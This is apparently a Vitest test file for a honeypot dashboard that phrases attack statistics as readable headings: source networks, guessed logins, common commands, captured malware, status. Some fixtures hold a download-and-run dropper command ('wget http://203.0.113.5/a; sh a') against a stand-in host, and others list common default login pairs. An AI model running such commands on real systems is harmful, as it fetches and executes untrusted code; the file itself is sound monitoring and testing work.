import { describe, it, expect } from "vitest";
import * as A from "../lib/answers";
import { INCIDENTS } from "../lib/incidents";

const NOW = Date.parse("2026-12-24T09:00:00Z");

// Figures the API returned on 24 December 2026.
const CONCENTRATION = { events: 9461475, networks: 4191, thresholds: [{ share: 0.5, networks: 9 }, { share: 0.8, networks: 58 }] };
const TOP = [1555221, 806335, 563317, 456841, 415579, 315740, 296877, 249176, 214208, 179261];
const TOP_ASN = { rows: TOP.map((t, i) => ({ asn: 14061 + i, org: i ? "Example Ltd" : "DIGITALOCEAN-ASN", total: String(t), unique_ips: "4432" })) };
const SUMMARY = {
  attacks24h: 20404, peakEvents: 3087, peakHour: "2026-12-24T08:00:00.000Z", lifetimeEvents: 9712739,
  lifetimeUniqueIps: 37827, lifetimeCountries: 174, firstEventAt: "2025-11-24T11:17:57.647Z",
};
const ANATOMY = {
  attempts: 1954178, pairs: 306292, passwords: 165044, kinds: { same: 349918 },
  lengths: [{ length: 6, attempts: 347325 }, { length: 8, attempts: 492558 }], topUsernames: [{ username: "root", total: 687360 }],
};
const FILES = { total: 476, verdicts: { malicious: 342, suspicious: 0, clean: 69, notFound: 62, pending: 3 } };

const picked = (a) => a.parts.filter((p) => p.filter || p.pick);

describe("whoAnswer", () => {
  it("says how few networks send half", () => {
    const a = A.whoAnswer({ concentration: CONCENTRATION, topAsn: TOP_ASN, summary: SUMMARY });
    expect(a).toMatchObject({ id: "who", state: "ready", text: "9 of 4,191 networks sent half of all events." });
    expect(picked(a)).toEqual([{ text: "9 of 4,191 networks", filter: { kind: "networks", value: 0.5 } }]);
    expect(a.detail).toBe("The largest is DigitalOcean, with 1,555,221 events from 4,432 addresses.");
  });
  it("says half of what, when that is not all events or not known to be", () => {
    expect(A.whoAnswer({ concentration: CONCENTRATION }).text).toMatch(/half of the events whose network is known\.$/);
    const unknown = { ...SUMMARY, lifetimeEvents: 12_000_000 };
    expect(A.whoAnswer({ concentration: CONCENTRATION, topAsn: TOP_ASN, summary: unknown }).text).toMatch(/whose network is known/);
  });
  it("drops the claim when it is no finding", () => {
    expect(A.whoAnswer({ concentration: { networks: 12, thresholds: [{ share: 0.5, networks: 3 }] } })).toMatchObject({ state: "changed", text: "Events have come from 12 networks." });
    expect(A.whoAnswer({ concentration: { networks: 100, thresholds: [{ share: 0.5, networks: 50 }] } }).state).toBe("changed");
    expect(A.whoAnswer({ concentration: { networks: 0, thresholds: [] } }).state).toBe("missing");
  });
});

describe("guessAnswer", () => {
  it("states the share and what it is a share of", () => {
    expect(A.guessAnswer(ANATOMY)).toMatchObject({
      state: "ready", text: "18% of guesses use the username again as the password.", detail: "Of 1,954,178 login attempts, with 306,292 different pairs.",
    });
  });
  it("says something else when hardly any do", () => {
    expect(A.guessAnswer({ ...ANATOMY, kinds: { same: 12 } })).toMatchObject({ state: "changed", text: "1,954,178 login attempts, with 165,044 different passwords." });
    expect(A.guessAnswer({ attempts: 3, passwords: 1, pairs: 1, kinds: { same: 3 } }).state).toBe("changed");
  });
});

describe("insideAnswer", () => {
  const uname = { command: "uname -s -v -n -r -m", total: "362379", tags: ["T1082"] };
  const dropper = { command: "wget http://203.0.113.5/a; sh a", total: "400000", tags: ["T1105", "T1059", "T1082"] };
  it("claims it only while most runs do nothing but ask", () => {
    const a = A.insideAnswer({ rows: [uname, { command: "echo ok", total: "29078", tags: [] }] });
    expect(a).toMatchObject({ state: "ready", text: "Their most common commands ask what kind of machine they have reached.", detail: "93% of the 391,457 times the 2 most common commands were run." });
    expect(picked(a)[0].filter).toEqual({ kind: "technique", value: "T1082" });
  });
  it("describes the most common command otherwise", () => {
    expect(A.insideAnswer({ rows: [uname, dropper] })).toMatchObject({
      state: "changed", text: "Their most common command downloads a from 203.0.113.5, then runs it.", detail: "It has been run 400,000 times.",
    });
    expect(A.insideAnswer({ rows: [{ command: "frobnicate", total: "7", tags: [] }] }).text).toBe("They have run one command 7 times.");
  });
});

describe("leftAnswer", () => {
  it("sorts the files by what VirusTotal said when it was asked", () => {
    const a = A.leftAnswer(FILES);
    expect(a.text).toBe("476 files. 342 are flagged as malware, and 62 had never been seen by VirusTotal.");
    expect(picked(a).map((p) => p.filter.value)).toEqual(["malicious", "notFound"]);
    expect(a.detail).toMatch(/at least one antivirus engine.*69 are flagged by no engine and 3 have not been looked up yet\.$/);
  });
  it("leaves out what there is none of", () => {
    expect(A.leftAnswer({ total: 5, verdicts: { malicious: 1, clean: 4, notFound: 0 } }).text).toBe("5 files. 1 is flagged as malware.");
    expect(A.leftAnswer({ total: 5, verdicts: { malicious: 0, clean: 5 } })).toMatchObject({ state: "changed", text: "5 files caught so far." });
    expect(A.leftAnswer({ total: 5, verdicts: { notFound: 2 } }).text).toMatch(/2 had never been seen before\.$/);
    expect(A.leftAnswer({ total: 0 }).state).toBe("changed");
  });
});

describe("oldFilesHeading", () => {
  const file = (first_seen, vt_first_submission_date, vt_malicious = 9) => ({ vt_found: true, vt_malicious, first_seen, vt_first_submission_date });
  const OLD = file("2026-12-20", "2023-03-17");
  const NEW = file("2026-12-20", "2026-12-21");
  it("counts the flagged files that were over a year old", () => {
    expect(A.oldFilesHeading({ total: 4, rows: [OLD, OLD, NEW, file("2026-12-20", "2020-01-01", 0)] }).text).toBe(
      "Most of it is old: 2 of the 3 flagged files had been on VirusTotal for over a year when they arrived."
    );
  });
  it("drops 'most' when it is not, and the claim when there are none", () => {
    expect(A.oldFilesHeading({ total: 3, rows: [OLD, NEW, NEW] }).text).toBe("1 of the 3 flagged files had been on VirusTotal for over a year when it arrived.");
    expect(A.oldFilesHeading({ total: 1, rows: [NEW] }).state).toBe("changed");
    expect(A.oldFilesHeading({ total: 2, rows: [OLD, file("2026-12-20", null)] }).text).toMatch(/1 of the 1 flagged files with a date/);
  });
  it("does not answer for all of them from a page of them", () => {
    expect(A.oldFilesHeading({ total: 476, rows: [OLD, OLD] }).state).toBe("missing");
  });
});

describe("serversHeading", () => {
  const h = (first, last, urls = []) => ({ first_seen: first, last_seen: last, urls });
  it("counts the ones seen on one day, by UTC", () => {
    const rows = [h("2026-10-01T00:10:00Z", "2026-10-01T23:50:00Z"), h("2026-10-01T23:50:00Z", "2026-10-02T00:10:00Z")];
    expect(A.serversHeading({ total: 2, rows }).text).toBe("2 servers. 1 of them was seen on a single day.");
    expect(A.serversHeading({ total: 86, rows })).toMatchObject({ state: "changed", text: "86 servers." });
  });
  it("finds the file names that several servers use", () => {
    const rows = [
      h("a", "b", ["http://203.0.113.5/linux", "http://203.0.113.5/x/linux?a=1", "http://203.0.113.5/$f", "http://203.0.113.5"]),
      h("a", "b", ["http://203.0.113.6:81/bins/linux", "http://203.0.113.6/only"]),
    ];
    expect(A.sharedFileNames({ rows })).toEqual([{ name: "linux", servers: 2, pick: "name:linux" }]);
    expect(A.sharedFileNames(null)).toEqual([]);
  });
});

describe("runningAnswer", () => {
  it("takes the count and the month from the incidents", () => {
    expect(INCIDENTS).toHaveLength(6);
    expect(A.runningAnswer(NOW).text).toBe("Six things have broken since August. Here is what went wrong and what changed.");
    expect(A.runningAnswer(Date.parse("2027-09-01")).text).toMatch(/since August 2026\./);
  });
});

describe("nowAnswer", () => {
  it("finds the busiest hour itself, since peakHour is only the newest", () => {
    const hours = [{ hour: "2026-12-23T23:00:00.000Z", events: 3087 }, { hour: "2026-12-24T08:00:00.000Z", events: 1094 }];
    const a = A.nowAnswer({ summary: SUMMARY, hours });
    expect(a.text).toBe("20,404 events in the past 24 hours.");
    expect(a.detail).toMatch(/^The busiest hour began at \d\d:00, with 3,087 events\.$/);
    expect(A.nowAnswer({ summary: SUMMARY }).detail).toBe("");
  });
  it("does not go quiet about a quiet day", () => {
    expect(A.nowAnswer({ summary: { attacks24h: 0 } })).toMatchObject({ state: "changed", text: "Nothing has been recorded in the past 24 hours." });
  });
});

describe("section headings", () => {
  it("names the busiest country while it is ahead", () => {
    const rows = [{ country_iso: "NL", total: "2219136", unique_ips: "2598" }, { country_iso: "US", total: "1088866", unique_ips: "6887" }];
    const a = A.countryHeading({ countries: rows, summary: SUMMARY });
    expect(a.text).toBe("23% of events came from addresses in the Netherlands, more than from any other country.");
    expect(picked(a)).toEqual([{ text: "the Netherlands", pick: "cc:NL" }]);
    expect(A.countryHeading({ countries: [rows[0], { ...rows[1], total: rows[0].total }] }).state).toBe("changed");
  });
  it("names the software only when it is most of it", () => {
    const clients = { days: 30, versioned: 100, versionCount: 3, fingerprints: 2, versions: [{ client_version: "SSH-2.0-Go", sessions: 84 }], hassh: [{ ips: 693, countries: 80, client_version: "SSH-2.0-libssh_0.9.6" }] };
    expect(A.clientHeading(clients).text).toBe("In the past 30 days, 84% of visits came from software that calls itself Go.");
    expect(A.clientHeading({ ...clients, versions: [{ client_version: "SSH-2.0-Go", sessions: 40 }] }).text).toBe("3 kinds of SSH software connected in the past 30 days.");
    expect(A.fingerprintHeading(clients).text).toBe("693 addresses in 80 countries share one SSH fingerprint.");
    expect(A.fingerprintHeading({ ...clients, hassh: [] }).state).toBe("changed");
  });
  it("covers the peers, the relay and the probes", () => {
    const peers = { total: 2127, lists: 191, emptyLists: 50, distribution: { core: 83 } };
    expect(A.peerHeading(peers)).toMatchObject({ text: "A botnet worm listed 2,127 other machines. 83 of them were on 15 or more of its lists.", detail: "From 191 lists caught here, 50 of them empty." });
    expect(A.peerHeading({ ...peers, distribution: { core: 0 } }).text).toBe("A botnet worm listed 2,127 other machines.");
    expect(A.relayHeading({ days: 30, requests: 39038, sources: 456, destinations: 240 }).text).toBe("456 addresses tried to pass traffic through the server.");
    expect(A.relayHeading({ days: 30, requests: 0 }).state).toBe("changed");
    const rows = Array(50).fill({});
    expect(A.probeHeading({ rows, total: 50 }, 50).text).toBe("At least 50 different commands look like a check for a honeypot.");
    expect(A.probeHeading({ rows, total: 50 }, 500).text).toMatch(/^50 /);
  });
  it("covers usernames and lengths", () => {
    expect(A.usernameHeading(ANATOMY).text).toBe("35% of guesses are for the account root.");
    expect(A.lengthHeading(ANATOMY).text).toBe("The most common length is 8 characters, in 25% of guesses.");
    expect(A.lengthHeading({ attempts: 10, lengths: [{ length: 20, attempts: 6 }] }).text).toMatch(/20 or more characters, in 60%/);
  });
  it("answers whether it works, in the status page's words when it does not", () => {
    const ok = { state: "ok", problems: [], delivery: { lastEventAt: "2026-12-24T08:59:53Z" } };
    expect(A.workingHeading(ok, false, NOW).text).toBe("Yes. The newest event arrived 7 seconds ago.");
    expect(A.workingHeading({ ...ok, state: "degraded", problems: ["events-stale"] }, false, NOW)).toMatchObject({ state: "changed", text: "No new events are arriving." });
    expect(A.workingHeading(null, true, NOW).text).toBe("The API is not responding.");
    expect(A.workingHeading(null, false, NOW).state).toBe("missing");
  });
  it("covers the history", () => {
    const summary = { days: 395, daysWithData: 383, medianDay: 19953, busiestDay: { day: "2026-05-22", events: 173719 } };
    expect(A.historyHeading({ summary }).text).toBe("A typical day brings 19,953 events. The busiest, 22 May 2026, brought 173,719.");
    expect(A.historyHeading({ summary: { ...summary, busiestDay: null } }).state).toBe("changed");
  });
});

describe("the front page", () => {
  const at = (s, over) => ({ timestamp: `2026-12-20T09:19:${s}.000Z`, username: null, password: null, command: null, ...over });
  const events = [at("01"), at("02", { username: "root", password: "x" }), at("03", { command: "wget http://203.0.113.5/a" }), at("04", { command: "sh a" })];
  it("sums up the featured visit with its one command count", () => {
    const a = A.breakInAnswer({ session: { country_iso: "CZ", duration_ms: 17961, truncated: false }, events });
    expect(a).toMatchObject({
      state: "ready", detail: "2 commands in one visit.",
      text: "This one took 18 seconds. An address in Czechia logged in as root, downloaded a from 203.0.113.5 and tried to run it.",
    });
    expect(A.breakInAnswer({ session: { duration_ms: 12 }, events }).text).toMatch(/^One address logged in/);
    expect(A.breakInAnswer({ session: {}, events: [at("01")] }).state).toBe("missing");
  });
  it("says what has been recorded so far", () => {
    expect(A.soFar(SUMMARY, Date.parse("2026-12-24T01:00:00Z")).text).toBe(
      "In 13 months it has recorded 9.7 million events: connections, login attempts and commands from 37,827 addresses in 174 countries."
    );
    expect(A.soFar({ ...SUMMARY, lifetimeEvents: 512, firstEventAt: "2026-12-20T00:00:00Z" }, NOW).text).toMatch(/^In 4 days it has recorded 512 events/);
  });
});

describe("every answer", () => {
  const all = [
    A.whoAnswer, A.guessAnswer, A.insideAnswer, A.leftAnswer, A.nowAnswer, A.breakInAnswer, A.soFar, A.countryHeading, A.clientHeading,
    A.fingerprintHeading, A.peerHeading, A.usernameHeading, A.lengthHeading, A.probeHeading, A.relayHeading, A.oldFilesHeading, A.serversHeading,
    A.historyHeading, A.workingHeading,
  ];
  it("has a sentence without figures while its data is missing or empty", () => {
    for (const f of all)
      for (const data of [undefined, {}, ...(f === A.whoAnswer || f === A.nowAnswer || f === A.countryHeading ? [] : [null])]) {
        // An empty object is no answer from these two endpoints.
        if ((f === A.relayHeading || f === A.workingHeading) && data) continue;
        const a = f(data);
        expect(a.state, f.name).toBe("missing");
        expect(a.text, f.name).toMatch(/^[A-Z][^0-9]*(?:24 hours)?\.$/);
      }
  });
  it("answers all six questions from whatever has arrived", () => {
    expect(Object.keys(A.answersFrom({}, NOW))).toEqual(Object.keys(A.QUESTIONS));
    const a = A.answersFrom({ concentration: CONCENTRATION, topAsn: TOP_ASN, summary: SUMMARY, anatomy: ANATOMY, files: FILES }, NOW);
    expect([a.who, a.guess, a.inside, a.left, a.running, a.now].map((x) => x.state)).toEqual(["ready", "ready", "missing", "ready", "ready", "ready"]);
  });
});

describe("the headings of the logins and the commands", () => {
  const creds = {
    total: 306292,
    rows: [
      { username: "admin", password: "admin123", total: "85434", unique_ips: "1345" },
      { username: "root", password: "root", total: "5308", unique_ips: "3501" },
      { username: "a", password: "b", total: "700", unique_ips: "300" },
    ],
  };
  it("names the most common login, and the one tried by the most addresses", () => {
    const a = A.pairHeading(creds);
    expect(a.text).toBe("The most common login, admin / admin123, has been tried 85,434 times.");
    expect(picked(a)[0].pick).toBe("cred:admin/admin123");
    expect(a.detail).toBe("It came from 1,345 addresses. The one tried by the most addresses, 3,501 of them, is root / root.");
  });
  it("does not claim the second when a pair further down could beat it", () => {
    const rows = creds.rows.map((r) => ({ ...r, total: "9000" }));
    expect(A.pairHeading({ ...creds, rows }).detail).toBe("It came from 1,345 addresses.");
    expect(A.pairHeading(null).state).toBe("missing");
  });

  const commands = { rows: [{ command: "uname", total: "362379", unique_ips: "437" }], counts: { T1105: 160, T1098: 108 }, allTotal: 20000 };
  it("says how many commands there are, and how many can be searched", () => {
    expect(A.commandHeading(commands, { uniqueCommands: 424257 })).toMatchObject({
      text: "One command has been run 362,379 times, by 437 addresses.",
      detail: "424,257 different commands recorded. The 20,000 run most can be searched here.",
    });
    expect(A.commandHeading({ ...commands, allTotal: 30 }).detail).toBe("30 different commands recorded.");
    expect(A.commandHeading(null).state).toBe("missing");
  });
  it("counts the techniques that change something, out of all that were counted", () => {
    expect(A.techniqueHeading(commands).text).toBe("Of the 20,000 most run commands, 160 use a download program and 108 touch who can log in.");
    expect(A.techniqueHeading({ allTotal: 20000, counts: { T1105: 1 } }).text).toBe("Of the 20,000 most run commands, 1 uses a download program.");
    expect(A.techniqueHeading({ allTotal: 20000, counts: { T1105: 0 } }).state).toBe("changed");
    expect(A.techniqueHeading(undefined).state).toBe("missing");
  });
});
